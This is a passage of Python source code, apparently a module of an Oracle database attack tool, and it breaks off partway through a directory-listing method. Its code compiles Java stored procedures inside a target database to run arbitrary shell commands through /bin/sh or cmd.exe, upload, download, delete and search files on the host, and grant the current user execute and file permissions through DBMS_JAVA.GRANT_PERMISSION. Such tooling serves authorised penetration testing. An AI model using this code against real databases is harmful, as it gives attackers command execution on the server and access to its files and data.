#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from OracleDatabase import OracleDatabase
import logging, subprocess
from threading import Thread
from Utils import checkOptionsGivenByTheUser,generateRandomString
from Constants import *

class Java (OracleDatabase):
	'''
	Allow to use Java remotly
	'''
	def __init__(self,args):
		'''
		Constructor
		'''
		logging.debug("Java object created")
		OracleDatabase.__init__(self,args)
		self.SOURCE_OS_COMMAND_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSCommand" AS
  import java.io.*;
  public class OSCommand {
	public static String executeCommand(String command) {
	  final StringBuffer sb = new StringBuffer();
	  try {
		String[] finalCommand;
		if (System.getProperty("os.name").toLowerCase().indexOf("windows") != -1) {
		  // Use the command interpreter from %ComSpec% (its canonical full path), and
		  // fall back to "cmd.exe" (resolved via PATH). Do NOT build the path from
		  // %SystemRoot%: that variable is often null in the Oracle JVM, which produced
		  // "null\system32\cmd.exe" and a silently empty result.
		  String comSpec = System.getenv("ComSpec");
		  if (comSpec == null || comSpec.length() == 0) { comSpec = "cmd.exe"; }
		  finalCommand = new String[]{ comSpec, "/c", command };
		} else { // Linux or Unix
		  finalCommand = new String[]{ "/bin/sh", "-c", command };
		}
		final Process pr = Runtime.getRuntime().exec(finalCommand);
		// Drain stdout and stderr concurrently to avoid pipe-buffer deadlock
		Thread stdoutThread = new Thread(new Runnable() {
		  public void run() {
			try {
			  BufferedReader br = new BufferedReader(new InputStreamReader(pr.getInputStream()));
			  String line;
			  while ((line = br.readLine()) != null) {
				sb.append(line + "\n");
			  }
			  br.close();
			} catch (IOException ioe) {
			  sb.append("IOException stdout: " + ioe.getMessage() + "\n");
			}
		  }
		});
		Thread stderrThread = new Thread(new Runnable() {
		  public void run() {
			try {
			  BufferedReader br = new BufferedReader(new InputStreamReader(pr.getErrorStream()));
			  String line;
			  while ((line = br.readLine()) != null) {
				sb.append("stderr:" + line + "\n");
			  }
			  br.close();
			} catch (IOException ioe) {
			  sb.append("IOException stderr: " + ioe.getMessage() + "\n");
			}
		  }
		});
		stdoutThread.start();
		stderrThread.start();
		stdoutThread.join();
		stderrThread.join();
		pr.waitFor();
	  } catch (Exception ex) {
		sb.append("Exception: " + ex.getMessage());
	  }
	  return sb.toString();
	}
  }"""
		self.SOURCE_OS_COMMAND_RAW_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION oscmd_raw (p_command IN VARCHAR2) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSCommand.executeCommand (java.lang.String) return java.lang.String';"
		self.SOURCE_OS_COMMAND_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION oscmd (p_command IN VARCHAR2) RETURN CLOB AS BEGIN RETURN TO_CLOB(oscmd_raw(p_command)); END;"
		self.SOURCE_OS_COMMAND_EXEC = "select oscmd('{0}') from dual"
		self.SOURCE_DROP_CLASS = "DROP JAVA SOURCE \"OSCommand\""
		self.SOURCE_DROP_OS_COMMAND_RAW = "DROP FUNCTION oscmd_raw"
		self.SOURCE_DROP_OS_COMMAND = "DROP FUNCTION oscmd"
		# List a directory with java.io.File (runs inside the JVM; no OS command / no child process,
		self.SOURCE_LIST_DIR_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSListDir" AS
  import java.io.*;
  public class OSListDir {
	public static String list(String path) {
	  final StringBuffer sb = new StringBuffer();
	  try {
		File dir = new File(path);
		File[] files = dir.listFiles();
		if (files == null) {
		  sb.append("Cannot list (not a directory, does not exist, or not permitted): " + path + "\n");
		} else {
		  // Probe each attribute independently: a SecurityException on one entry (e.g. no write
		  // permission for a low-privileged user) must not abort the whole listing. The name
		  // needs no permission, so every entry is always reported; unknown attributes show "?".
		  for (int i = 0; i < files.length; i++) {
			File f = files[i];
			String type = "?", r = "?", w = "?";
			long len = -1;
			try { type = f.isDirectory() ? "d" : "-"; } catch (Exception e) {}
			try { r = f.canRead() ? "r" : "-"; } catch (Exception e) {}
			try { w = f.canWrite() ? "w" : "-"; } catch (Exception e) {}
			try { len = f.length(); } catch (Exception e) {}
			sb.append(type + r + w + "\t" + len + "\t" + f.getName() + "\n");
		  }
		}
	  } catch (Exception ex) {
		sb.append("Exception: " + ex.getMessage());
	  }
	  return sb.toString();
	}
  }"""
		self.SOURCE_LIST_DIR_RAW_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION oslsdir_raw (p_path IN VARCHAR2) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSListDir.list (java.lang.String) return java.lang.String';"
		self.SOURCE_LIST_DIR_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION oslsdir (p_path IN VARCHAR2) RETURN CLOB AS BEGIN RETURN TO_CLOB(oslsdir_raw(p_path)); END;"
		self.SOURCE_LIST_DIR_EXEC = "select oslsdir('{0}') from dual"
		self.SOURCE_DROP_LIST_DIR_CLASS = "DROP JAVA SOURCE \"OSListDir\""
		self.SOURCE_DROP_LIST_DIR_RAW = "DROP FUNCTION oslsdir_raw"
		self.SOURCE_DROP_LIST_DIR = "DROP FUNCTION oslsdir"
		# Upload a local file with java.io (runs inside the JVM; no OS command). The file is sent in
		# hex-encoded chunks (hex needs no library, so it works from Oracle 11.1's Java 1.5 to 21c).
		# First chunk truncates/creates the remote file (append=false), the rest append.
		self.SOURCE_UPLOAD_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSUploadFile" AS
  import java.io.*;
  public class OSUploadFile {
	public static String append(String path, String hexChunk, int truncateFirst) {
	  try {
		byte[] data = new byte[hexChunk.length()/2];
		for (int i = 0; i < data.length; i++) {
		  data[i] = (byte) Integer.parseInt(hexChunk.substring(2*i, 2*i+2), 16);
		}
		FileOutputStream fos = new FileOutputStream(path, truncateFirst == 0);
		fos.write(data);
		fos.close();
		return "OK";
	  } catch (Exception ex) {
		return "Exception: " + ex.getMessage();
	  }
	}
  }"""
		self.SOURCE_UPLOAD_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osupload (p_path IN VARCHAR2, p_hex IN VARCHAR2, p_trunc IN NUMBER) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSUploadFile.append (java.lang.String, java.lang.String, int) return java.lang.String';"
		self.SOURCE_DROP_UPLOAD_CLASS = "DROP JAVA SOURCE \"OSUploadFile\""
		self.SOURCE_DROP_UPLOAD_FUNCTION = "DROP FUNCTION osupload"
		# Download a remote file with java.io (runs inside the JVM; no OS command). The file is read
		# in chunks with RandomAccessFile (seek+readFully) and returned hex-encoded (hex needs no
		# library, so it works from Oracle 11.1's Java 1.5 to 21c). Python loops until "" (EOF).
		self.SOURCE_DOWNLOAD_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSDownloadFile" AS
  import java.io.*;
  public class OSDownloadFile {
	public static String read(String path, int offset, int length) {
	  try {
		RandomAccessFile raf = new RandomAccessFile(path, "r");
		long len = raf.length();
		if (offset >= len) { raf.close(); return ""; }
		int toRead = (int) Math.min((long) length, len - (long) offset);
		byte[] buf = new byte[toRead];
		raf.seek((long) offset);
		raf.readFully(buf);
		raf.close();
		StringBuffer sb = new StringBuffer();
		for (int i = 0; i < buf.length; i++) {
		  String h = Integer.toHexString(buf[i] & 0xFF);
		  if (h.length() == 1) { sb.append('0'); }
		  sb.append(h);
		}
		return sb.toString();
	  } catch (Exception ex) {
		return "Exception: " + ex.getMessage();
	  }
	}
  }"""
		self.SOURCE_DOWNLOAD_RAW_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osdownload_raw (p_path IN VARCHAR2, p_offset IN NUMBER, p_length IN NUMBER) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSDownloadFile.read (java.lang.String, int, int) return java.lang.String';"
		# Return a CLOB (not VARCHAR2): the per-chunk hex is up to 32000 chars and would overflow the
		# VARCHAR2 return buffer of a direct callfunc (ORA-06502). TO_CLOB('') is NULL -> signals EOF.
		self.SOURCE_DOWNLOAD_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osdownload (p_path IN VARCHAR2, p_offset IN NUMBER, p_length IN NUMBER) RETURN CLOB AS BEGIN RETURN TO_CLOB(osdownload_raw(p_path, p_offset, p_length)); END;"
		self.SOURCE_DOWNLOAD_EXEC = "select osdownload('{0}', {1}, {2}) from dual"
		self.SOURCE_DROP_DOWNLOAD_CLASS = "DROP JAVA SOURCE \"OSDownloadFile\""
		self.SOURCE_DROP_DOWNLOAD_RAW = "DROP FUNCTION osdownload_raw"
		self.SOURCE_DROP_DOWNLOAD_FUNCTION = "DROP FUNCTION osdownload"
		# System information from java.lang.System properties (no OS command). Each property is read
		# independently so one denied PropertyPermission does not abort the rest ("?" is shown).
		self.SOURCE_INFO_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSInfo" AS
  public class OSInfo {
	public static String get() {
	  StringBuffer sb = new StringBuffer();
	  String[] keys = {"os.name","os.version","os.arch","user.name","user.home","user.dir","java.version","java.home"};
	  for (int i = 0; i < keys.length; i++) {
		String v;
		try { v = System.getProperty(keys[i]); } catch (Exception e) { v = "? (" + e.getMessage() + ")"; }
		sb.append(keys[i] + " = " + (v == null ? "" : v) + "\n");
	  }
	  return sb.toString();
	}
  }"""
		self.SOURCE_INFO_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osinfo RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSInfo.get () return java.lang.String';"
		self.SOURCE_DROP_INFO_CLASS = "DROP JAVA SOURCE \"OSInfo\""
		self.SOURCE_DROP_INFO_FUNCTION = "DROP FUNCTION osinfo"
		# Delete a remote file (or empty directory) with java.io.File.delete() (runs inside the JVM; no
		# OS command). delete() returns false when the target does not exist or cannot be removed (e.g. a
		# non-empty directory); a denied FilePermission "delete" raises a SecurityException we return.
		self.SOURCE_RM_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSRemoveFile" AS
  import java.io.*;
  public class OSRemoveFile {
	public static String remove(String path) {
	  try {
		File f = new File(path);
		if (!f.exists()) { return "NOTFOUND"; }
		boolean wasDir = f.isDirectory();
		boolean ok = f.delete();
		if (ok) { return wasDir ? "OK_DIR" : "OK_FILE"; }
		return wasDir ? "FAILED_DIR_NOT_EMPTY_OR_DENIED" : "FAILED_DENIED_OR_IN_USE";
	  } catch (Exception ex) {
		return "Exception: " + ex.getMessage();
	  }
	}
  }"""
		self.SOURCE_RM_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osrm (p_path IN VARCHAR2) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSRemoveFile.remove (java.lang.String) return java.lang.String';"
		self.SOURCE_DROP_RM_CLASS = "DROP JAVA SOURCE \"OSRemoveFile\""
		self.SOURCE_DROP_RM_FUNCTION = "DROP FUNCTION osrm"
		# Metadata of one path with java.io.File (runs inside the JVM; no OS command). Read-only, so
		# the read FilePermission is enough (like --ls). Each attribute is probed independently so one
		# denied SecurityException does not abort the rest ("?" is shown). Only Java 1.5 APIs are used
		# (no canExecute(), which is Java 6+) so it works from Oracle 11.1 to 21c.
		self.SOURCE_STAT_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSStatFile" AS
  import java.io.*;
  import java.util.Date;
  public class OSStatFile {
	private static String probe(File f, String what) {
	  try {
		if (what.equals("absolutePath")) return f.getAbsolutePath();
		if (what.equals("exists")) return String.valueOf(f.exists());
		if (what.equals("type")) return f.isDirectory() ? "directory" : (f.isFile() ? "file" : "other");
		if (what.equals("size")) return String.valueOf(f.length());
		if (what.equals("lastModified")) { long m = f.lastModified(); return m == 0 ? "?" : (m + " (" + new Date(m).toString() + ")"); }
		if (what.equals("readable")) return String.valueOf(f.canRead());
		if (what.equals("writable")) return String.valueOf(f.canWrite());
		if (what.equals("hidden")) return String.valueOf(f.isHidden());
		return "?";
	  } catch (Exception e) { return "?"; }
	}
	public static String stat(String path) {
	  File f = new File(path);
	  String[] keys = {"absolutePath","exists","type","size","lastModified","readable","writable","hidden"};
	  StringBuffer sb = new StringBuffer();
	  for (int i = 0; i < keys.length; i++) {
		sb.append(keys[i] + " = " + probe(f, keys[i]) + "\n");
	  }
	  return sb.toString();
	}
  }"""
		self.SOURCE_STAT_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osstat (p_path IN VARCHAR2) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSStatFile.stat (java.lang.String) return java.lang.String';"
		self.SOURCE_DROP_STAT_CLASS = "DROP JAVA SOURCE \"OSStatFile\""
		self.SOURCE_DROP_STAT_FUNCTION = "DROP FUNCTION osstat"
		# Create a remote directory (and any missing parents) with java.io.File.mkdirs() (runs inside the
		# JVM; no OS command). Needs FilePermission "write" on the path. mkdirs() returns false when the
		# dir already exists or cannot be created; a denied permission raises a SecurityException.
		self.SOURCE_MKDIR_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSMakeDir" AS
  import java.io.*;
  public class OSMakeDir {
	public static String make(String path) {
	  try {
		File f = new File(path);
		if (f.exists()) { return f.isDirectory() ? "EXISTS_DIR" : "EXISTS_FILE"; }
		boolean ok = f.mkdirs();
		return ok ? "OK" : "FAILED_DENIED_OR_BAD_PARENT";
	  } catch (Exception ex) {
		return "Exception: " + ex.getMessage();
	  }
	}
	// Return (shallowest first, newline-separated) the directories that mkdirs(path) would have to
	// CREATE, i.e. path and each non-existing ancestor up to the first ancestor that already exists.
	// These are exactly the dirs that need a FilePermission "write" grant (mkdir checks write on each
	// created dir, not on the existing parent), so --allow-fileio can grant precisely them.
	public static String missing(String path) {
	  try {
		StringBuffer sb = new StringBuffer();
		File cur = new File(path);
		StringBuffer rev = new StringBuffer();
		java.util.ArrayList list = new java.util.ArrayList();
		while (cur != null) {
		  boolean exists;
		  try { exists = cur.exists(); } catch (Exception e) { exists = false; }
		  if (exists) { break; }
		  String ap;
		  try { ap = cur.getAbsolutePath(); } catch (Exception e) { ap = cur.getPath(); }
		  list.add(ap);
		  cur = cur.getParentFile();
		}
		for (int i = list.size() - 1; i >= 0; i--) { sb.append((String) list.get(i)); sb.append("\n"); }
		return sb.toString();
	  } catch (Exception ex) {
		return "Exception: " + ex.getMessage();
	  }
	}
  }"""
		self.SOURCE_MKDIR_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osmkdir (p_path IN VARCHAR2) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSMakeDir.make (java.lang.String) return java.lang.String';"
		self.SOURCE_MKDIR_MISSING_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osmkdir_missing (p_path IN VARCHAR2) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSMakeDir.missing (java.lang.String) return java.lang.String';"
		self.SOURCE_DROP_MKDIR_CLASS = "DROP JAVA SOURCE \"OSMakeDir\""
		self.SOURCE_DROP_MKDIR_FUNCTION = "DROP FUNCTION osmkdir"
		self.SOURCE_DROP_MKDIR_MISSING_FUNCTION = "DROP FUNCTION osmkdir_missing"
		# Recursively find files/dirs whose name contains a pattern (case-insensitive) under a start
		# directory, with java.io.File.listFiles() (runs inside the JVM; no OS command). Read-only, so
		# the read FilePermission is enough (like --ls). A subtree we cannot list (permission denied) is
		# skipped silently. Hard caps avoid a runaway on huge trees and keep the VARCHAR2 return (then
		# wrapped in a CLOB, like --ls) under the 32767 limit: max depth, max matches, max output chars.
		self.SOURCE_FIND_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSFindFile" AS
  import java.io.*;
  public class OSFindFile {
	static final int MAX_DEPTH = 25;
	static final int MAX_MATCHES = 1000;
	static final int MAX_CHARS = 30000;
	static StringBuffer out;
	static int count;
	static boolean truncated;
	public static String find(String dir, String pattern) {
	  out = new StringBuffer();
	  count = 0;
	  truncated = false;
	  try {
		File root = new File(dir);
		if (!root.exists()) { return "NOTFOUND"; }
		String pat = (pattern == null) ? "" : pattern.toLowerCase();
		walk(root, pat, 0);
		if (truncated) { out.append("... (truncated: limit reached)\n"); }
		return out.toString();
	  } catch (Exception ex) {
		return "Exception: " + ex.getMessage();
	  }
	}
	private static void walk(File d, String pat, int depth) {
	  if (truncated || depth > MAX_DEPTH) { return; }
	  File[] entries;
	  try { entries = d.listFiles(); } catch (Exception e) { return; }
	  if (entries == null) { return; }
	  for (int i = 0; i < entries.length; i++) {
		if (truncated) { return; }
		File e = entries[i];
		String name;
		try { name = e.getName(); } catch (Exception ex) { continue; }
		if (pat.length() == 0 || name.toLowerCase().indexOf(pat) >= 0) {
		  String p;
		  try { p = e.getAbsolutePath(); } catch (Exception ex) { p = name; }
		  if (count >= MAX_MATCHES || out.length() + p.length() + 1 > MAX_CHARS) { truncated = true; return; }
		  out.append(p + "\n");
		  count++;
		}
		boolean isDir = false;
		try { isDir = e.isDirectory(); } catch (Exception ex) { isDir = false; }
		if (isDir) { walk(e, pat, depth + 1); }
	  }
	}
  }"""
		self.SOURCE_FIND_RAW_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osfind_raw (p_dir IN VARCHAR2, p_pattern IN VARCHAR2) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSFindFile.find (java.lang.String, java.lang.String) return java.lang.String';"
		self.SOURCE_FIND_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osfind (p_dir IN VARCHAR2, p_pattern IN VARCHAR2) RETURN CLOB AS BEGIN RETURN TO_CLOB(osfind_raw(p_dir, p_pattern)); END;"
		self.SOURCE_FIND_EXEC = "select osfind('{0}', '{1}') from dual"
		self.SOURCE_DROP_FIND_CLASS = "DROP JAVA SOURCE \"OSFindFile\""
		self.SOURCE_DROP_FIND_RAW = "DROP FUNCTION osfind_raw"
		self.SOURCE_DROP_FIND_FUNCTION = "DROP FUNCTION osfind"
		# Recursively search file CONTENTS for a (case-insensitive) substring under a directory, with
		# java.io (runs inside the JVM; no OS command / no child process, so it works on Windows too).
		# Read-only (read permission is enough, like --ls). Bounded so it cannot run away: a caller-given
		# max recursion depth and time budget (ms), plus hard caps on files scanned, matches, output size,
		# per-file size (big files skipped) and binary files (skipped on a NUL byte, like grep -I). On the
		# budget/caps it returns the PARTIAL results it already has with a STATUS marker. Java 1.5 APIs only.
		self.SOURCE_GREP_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSGrepFile" AS
  import java.io.*;
  public class OSGrepFile {
	static final int MAX_MATCHES = 1000;
	static final int MAX_CHARS = 30000;
	static final int MAX_FILES = 50000;
	static final long MAX_FILE_SIZE = 10L * 1024L * 1024L;
	static final int MAX_LINE = 300;
	static final int SNIFF = 8000;
	static StringBuffer out;
	static int matches;
	static int files;
	static boolean truncated;
	static boolean timedout;
	static long deadline;
	public static String grep(String dir, String pattern, int maxDepth, int timeoutMs) {
	  out = new StringBuffer();
	  matches = 0; files = 0; truncated = false; timedout = false;
	  deadline = System.currentTimeMillis() + (long) timeoutMs;
	  try {
		File root = new File(dir);
		if (!root.exists()) { return "NOTFOUND"; }
		String pat = (pattern == null) ? "" : pattern.toLowerCase();
		boolean isDir = false;
		try { isDir = root.isDirectory(); } catch (Exception ex) { isDir = false; }
		if (isDir) { walk(root, pat, maxDepth, 0); } else { scan(root, pat); }
		String status = timedout ? "TIMEOUT" : (truncated ? "TRUNCATED" : "OK");
		return "STATUS " + status + " files=" + files + " matches=" + matches + "\n" + out.toString();
	  } catch (Exception ex) {
		return "Exception: " + ex.getMessage();
	  }
	}
	private static boolean stop() {
	  if (truncated || timedout) { return true; }
	  if (System.currentTimeMillis() > deadline) { timedout = true; return true; }
	  if (matches >= MAX_MATCHES || files >= MAX_FILES || out.length() >= MAX_CHARS) { truncated = true; return true; }
	  return false;
	}
	private static void walk(File d, String pat, int maxDepth, int depth) {
	  if (stop() || depth > maxDepth) { return; }
	  File[] entries;
	  try { entries = d.listFiles(); } catch (Exception e) { return; }
	  if (entries == null) { return; }
	  for (int i = 0; i < entries.length; i++) {
		if (stop()) { return; }
		File e = entries[i];
		boolean isDir = false;
		try { isDir = e.isDirectory(); } catch (Exception ex) { isDir = false; }
		if (isDir) { walk(e, pat, maxDepth, depth + 1); } else { scan(e, pat); }
	  }
	}
	private static void scan(File f, String pat) {
	  if (stop()) { return; }
	  files++;
	  long len;
	  try { len = f.length(); } catch (Exception ex) { return; }
	  if (len > MAX_FILE_SIZE) { return; }
	  InputStream in = null; BufferedReader br = null;
	  try {
		in = new FileInputStream(f);
		byte[] sniff = new byte[SNIFF];
		int n = in.read(sniff);
		boolean binary = false;
		for (int i = 0; i < n; i++) { if (sniff[i] == 0) { binary = true; break; } }
		in.close(); in = null;
		if (binary) { return; }
		br = new BufferedReader(new FileReader(f));
		String line; int lineNo = 0;
		while ((line = br.readLine()) != null) {
		  lineNo++;
		  if (stop()) { break; }
		  if (line.toLowerCase().indexOf(pat) >= 0) {
			String shown = (line.length() > MAX_LINE) ? (line.substring(0, MAX_LINE) + "...") : line;
			String entry = f.getAbsolutePath() + ":" + lineNo + ":" + shown + "\n";
			if (out.length() + entry.length() > MAX_CHARS) { truncated = true; break; }
			out.append(entry);
			matches++;
			if (matches >= MAX_MATCHES) { truncated = true; break; }
		  }
		}
	  } catch (Exception ex) {
	  } finally {
		try { if (in != null) in.close(); } catch (Exception ex) {}
		try { if (br != null) br.close(); } catch (Exception ex) {}
	  }
	}
  }"""
		self.SOURCE_GREP_RAW_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osgrep_raw (p_dir IN VARCHAR2, p_pattern IN VARCHAR2, p_maxdepth IN NUMBER, p_timeout IN NUMBER) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSGrepFile.grep (java.lang.String, java.lang.String, int, int) return java.lang.String';"
		self.SOURCE_GREP_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osgrep (p_dir IN VARCHAR2, p_pattern IN VARCHAR2, p_maxdepth IN NUMBER, p_timeout IN NUMBER) RETURN CLOB AS BEGIN RETURN TO_CLOB(osgrep_raw(p_dir, p_pattern, p_maxdepth, p_timeout)); END;"
		self.SOURCE_GREP_EXEC = "select osgrep('{0}', '{1}', {2}, {3}) from dual"
		self.SOURCE_DROP_GREP_CLASS = "DROP JAVA SOURCE \"OSGrepFile\""
		self.SOURCE_DROP_GREP_RAW = "DROP FUNCTION osgrep_raw"
		self.SOURCE_DROP_GREP_FUNCTION = "DROP FUNCTION osgrep"
		# List filesystem roots with java.io.File.listRoots() (runs inside the JVM; no OS command). On
		# Windows this is the list of drive letters (C:\ D:\ ...), on Linux just "/". Each root's read/dir
		# flags are probed independently ("?" if denied). listRoots() is Java 1.2, so it works on 11.1.
		self.SOURCE_DRIVES_CLASS = r"""
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSListRoots" AS
  import java.io.*;
  public class OSListRoots {
	public static String list() {
	  try {
		File[] roots = File.listRoots();
		if (roots == null) { return ""; }
		StringBuffer sb = new StringBuffer();
		for (int i = 0; i < roots.length; i++) {
		  File r = roots[i];
		  String path, read = "?", dir = "?";
		  try { path = r.getAbsolutePath(); } catch (Exception e) { path = r.getPath(); }
		  try { read = r.canRead() ? "r" : "-"; } catch (Exception e) {}
		  try { dir = r.isDirectory() ? "d" : "-"; } catch (Exception e) {}
		  sb.append(dir + read + "\t" + path + "\n");
		}
		return sb.toString();
	  } catch (Exception ex) {
		return "Exception: " + ex.getMessage();
	  }
	}
  }"""
		self.SOURCE_DRIVES_CREATE_FUNCTION = "CREATE OR REPLACE FUNCTION osdrives RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'OSListRoots.list () return java.lang.String';"
		self.SOURCE_DROP_DRIVES_CLASS = "DROP JAVA SOURCE \"OSListRoots\""
		self.SOURCE_DROP_DRIVES_FUNCTION = "DROP FUNCTION osdrives"
		self.LINUX_CMD_ERROR = 'No such file or directory'
		self.JAVA_SESSION_CLEARED = "Java session state cleared"
		
	def allowJavaExectingSh(self):
		'''
		Allows current DB user executing /bin/sh
		'''
		logging.info(f"Trying to allow current db user ({self.args['user']}) executing /bin/sh over java")
		response = self.__execProc__("DBMS_JAVA.GRANT_PERMISSION",options=(self.args['user'].upper(), "SYS:java.io.FilePermission", "/bin/sh", 'execute'))
		if isinstance(response,Exception):
			logging.info("Impossible to allow current DB user {1} executing /bin/sh: {0}".format(self.cleanError(response), self.args['user']))
			return False
		logging.info(f"Allow executing /bin/sh over java for current user done")
		return True

	def allowJavaFileIO(self, remotePath, action):
		'''
		Grant the current DB user a java.io.FilePermission on remotePath for the given action
		('read'/'write'/'delete'/'execute'), so that --upload/--rm/--mkdir (and the read-only
		ops) can touch that path over java. This runs DBMS_JAVA.GRANT_PERMISSION, which itself
		requires a privileged user (JAVA_ADMIN-level): on a low-privileged account it fails and
		the op keeps printing the usual "a privileged user can run ..." hint.
		Returns True on success, else False.
		'''
		logging.info("Trying to grant java.io.FilePermission '{0}' on '{1}' to the current db user ({2})".format(action, remotePath, self.args['user']))
		response = self.__execProc__("DBMS_JAVA.GRANT_PERMISSION",options=(self.args['user'].upper(), "SYS:java.io.FilePermission", remotePath, action))
		if isinstance(response,Exception):
			logging.info("Impossible to grant '{0}' on '{1}' to the current db user {2}: {3}".format(action, remotePath, self.args['user'], self.cleanError(response)))
			self.args['print'].printImportantNotice("Could not auto-grant java.io.FilePermission '{0}' on `{1}` to {2} (the current user is probably not privileged enough to run DBMS_JAVA.GRANT_PERMISSION)".format(action, remotePath, self.args['user'].upper()))
			return False
		logging.info("Granted '{0}' on '{1}' over java for the current user".format(action, remotePath))
		self.args['print'].goodNews("Auto-granted java.io.FilePermission '{0}' on `{1}` to the current user ({2})".format(action, remotePath, self.args['user'].upper()))
		return True

	def createClassAndFunctionToExecOsCmd(self):
		'''
		CREATE AND COMPILE JAVA CLASS and CREATE FUNCTION TO CALL JAVA
		'''
		logging.info("Create and compile the java class")
		if "path-shell" in self.args:
			self.SOURCE_OS_COMMAND_CLASS = self.SOURCE_OS_COMMAND_CLASS.replace('"/bin/sh"','"'+self.args["path-shell"]+'"')
		status = self.__execPLSQL__(self.SOURCE_OS_COMMAND_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		else : 
			logging.info("Create a function to call java 1")
			status = self.__execPLSQL__(self.SOURCE_OS_COMMAND_RAW_CREATE_FUNCTION)
			if isinstance(status,Exception):
				logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
				return status
			logging.info("Create a function to call java 2")
			status = self.__execPLSQL__(self.SOURCE_OS_COMMAND_CREATE_FUNCTION)
			if isinstance(status,Exception):
				logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
				return status
			else : 
				return True
	
	def deleteClassAndFunctionToExecOsCmd(self):
		'''
		Delete the COMPILED JAVA CLASS and delete the CREATED FUNCTIONS
		'''
		logging.info("Delete the PL/SQL function created")
		status = self.__execPLSQL__(self.SOURCE_DROP_OS_COMMAND_RAW)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_OS_COMMAND)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		
		logging.info("Delete the java class compiled")
		status = self.__execPLSQL__(self.SOURCE_DROP_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def createClassAndFunctionToListDir(self):
		'''
		CREATE AND COMPILE the OSListDir JAVA CLASS and the functions to call it
		'''
		logging.info("Create and compile the java class to list directories")
		status = self.__execPLSQL__(self.SOURCE_LIST_DIR_CLASS)
		if isinstance(status,Exception):
			logging.info("Impossible to create and compile the java class: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_LIST_DIR_RAW_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		status = self.__execPLSQL__(self.SOURCE_LIST_DIR_CREATE_FUNCTION)
		if isinstance(status,Exception):
			logging.info("Impossible to create function to call java: {0}".format(self.cleanError(status)))
			return status
		return True

	def deleteClassAndFunctionToListDir(self):
		'''
		Delete the OSListDir JAVA CLASS and the created functions
		'''
		logging.info("Delete the PL/SQL functions and java class created for listing")
		status = self.__execPLSQL__(self.SOURCE_DROP_LIST_DIR_RAW)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_LIST_DIR)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the function: {0}".format(self.cleanError(status)))
		status = self.__execPLSQL__(self.SOURCE_DROP_LIST_DIR_CLASS)
		if isinstance(status,Exception):
			logging.warning("Impossible to drop the class: {0}".format(self.cleanError(status)))
			return status
		return True

	def listDirectory(self, path, printResponse=True):
		'''
		List files/folders in a remote directory using java.io.File.
		No OS command is executed (works on Windows and Linux).
		Returns the listing string, '' when empty/not listable, or an Exception.
		'''
		status = self.createClassAndFunctionToListDir()
		if status != True:
			self.args['print'].badNews("Impossible to use the JAVA library to list a directory: {0}".format(str(status)))
			return status
		escapedPath = path.replace("'", "''")
		logging.info("List the remote directory: {0}".format(path))
		data = self.__execQuery__(query=self.SOURCE_LIST_DIR_EXEC.format(escapedPath),ld=[])
		result = None
		if isinstance(data,Exception):
			logging.info("Impossible to list the directory: {0}".format(str(data)))
			self.args['print'].badNews("Impossible to list the directory `{0}`: {1}".format(path, self.cleanError(data)))
			result = data
		elif data[0][0] == None:
			self.args['print'].unknownNews("No entries returned for `{0}` (empty, not a directory, or not permitted)".format(path))
			result = ''
		else:
			result = data[0][0].read()
